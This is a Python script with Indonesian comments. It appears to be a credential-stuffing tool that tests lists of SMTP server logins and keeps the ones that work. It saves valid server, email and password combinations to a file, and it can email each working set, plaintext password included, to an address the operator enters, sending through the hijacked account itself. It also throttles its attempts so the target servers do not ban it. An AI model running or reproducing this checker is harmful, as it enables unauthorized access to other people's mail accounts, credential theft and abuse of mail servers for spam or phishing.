import asyncio
import aiosmtplib
import time
from colorama import Fore, init
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import smtplib  # Tetap digunakan untuk send_email, karena notifikasi email bisa sync

init(autoreset=True)

successful_smtps = []
total_checked = 0
target_email = ""

async def save_valid_smtp():
    if successful_smtps:
        with open("valid_smtps.txt", "a", encoding="utf-8") as file:
            file.write("\n".join(successful_smtps) + "\n")
        successful_smtps.clear()

def send_email(smtp_server, smtp_port, smtp_email, smtp_password):
    # Fungsi ini tetap sync karena hanya untuk notifikasi satu kali
    try:
        msg = MIMEMultipart()
        msg['From'] = smtp_email
        msg['To'] = target_email
        msg['Subject'] = "Valid SMTP Found - Notification"
        
        body = f"""
        Valid SMTP Server Found!
        
        Details:
        Server: {smtp_server}
        Port: {smtp_port}
        Email: {smtp_email}
        Password: {smtp_password}
        
        This email was sent using the valid SMTP server.
        """
        msg.attach(MIMEText(body, 'plain'))
        
        port = int(smtp_port)
        if port == 465:
            with smtplib.SMTP_SSL(smtp_server, port, timeout=30) as server:
                server.login(smtp_email, smtp_password)
                server.sendmail(smtp_email, target_email, msg.as_string())
        else:
            with smtplib.SMTP(smtp_server, port, timeout=30) as server:
                server.starttls()
                server.login(smtp_email, smtp_password)
                server.sendmail(smtp_email, target_email, msg.as_string())
        
        print(Fore.MAGENTA + f"[+] Email successfully sent to {target_email} using: {smtp_server}:{smtp_port}")
        return True
    except Exception as e:
        print(Fore.RED + f"[X] Failed to send email using {smtp_server}:{smtp_port} - Error: {str(e)}")
        return False

async def check_smtp(server, port, email, password):
    global total_checked
    try:
        port = int(port)
        use_tls = (port == 587)  # TLS untuk port 587, SSL untuk 465
        smtp = aiosmtplib.SMTP(hostname=server, port=port, use_tls=use_tls, timeout=15)
        await smtp.connect()
        await smtp.login(email, password)
        print(Fore.GREEN + f"[✔] WORKING: {server}|{port}|{email}|{password}")
        successful_smtps.append(f"{server}|{port}|{email}|{password}")
        
        if target_email:
            send_email(server, port, email, password)  # Sync call di dalam async
        
        await smtp.quit()
    
    except aiosmtplib.SMTPAuthenticationError:
        print(Fore.RED + f"[X] FAILED (AUTH): {server}|{port}|{email}|{password}")
    except aiosmtplib.SMTPConnectError:
        print(Fore.RED + f"[X] FAILED (CONNECT): {server}|{port}|{email}|{password}")
    except aiosmtplib.SMTPException as e:
        print(Fore.RED + f"[X] FAILED (SMTP ERROR): {server}|{port}|{email}|{password} | ERROR: {str(e)}")
    except Exception as e:
        print(Fore.RED + f"[X] FAILED (UNKNOWN): {server}|{port}|{email}|{password} | ERROR: {str(e)}")
    
    total_checked += 1
    print(Fore.CYAN + f"[#] Checked: {total_checked}")
    
    # Rate limiting: delay 0.5 detik antar percobaan untuk menghindari ban
    await asyncio.sleep(0.5)

async def process_smtp_list(file_name):
    try:
        with open(file_name, 'r', encoding='utf-8', errors='replace') as file:
            lines = file.readlines()

        valid_lines = [line.strip().split('|') for line in lines if line.count('|') == 3]
        total = len(valid_lines)

        print(Fore.YELLOW + f"[*] Total SMTPs: {total}")

        # Jalankan semua check secara async
        tasks = [check_smtp(*line) for line in valid_lines]
        await asyncio.gather(*tasks)

        # Simpan hasil akhir
        await save_valid_smtp()
        print(Fore.GREEN + "[✔] Done! Valid SMTPs saved in valid_smtps.txt")

    except FileNotFoundError:
        print(Fore.RED + f"[X] Error: File '{file_name}' not found.")
    except Exception as e:
        print(Fore.RED + f"[X] Error: {str(e)}")

if __name__ == "__main__":
    input_file = input("Enter the SMTP list file name: ")
    target_email = input("Enter your email to receive valid SMTPs: ").strip()
    if not target_email:
        print(Fore.YELLOW + "[!] No email provided - email notifications disabled")
    
    # Jalankan event loop asyncio
    asyncio.run(process_smtp_list(input_file))
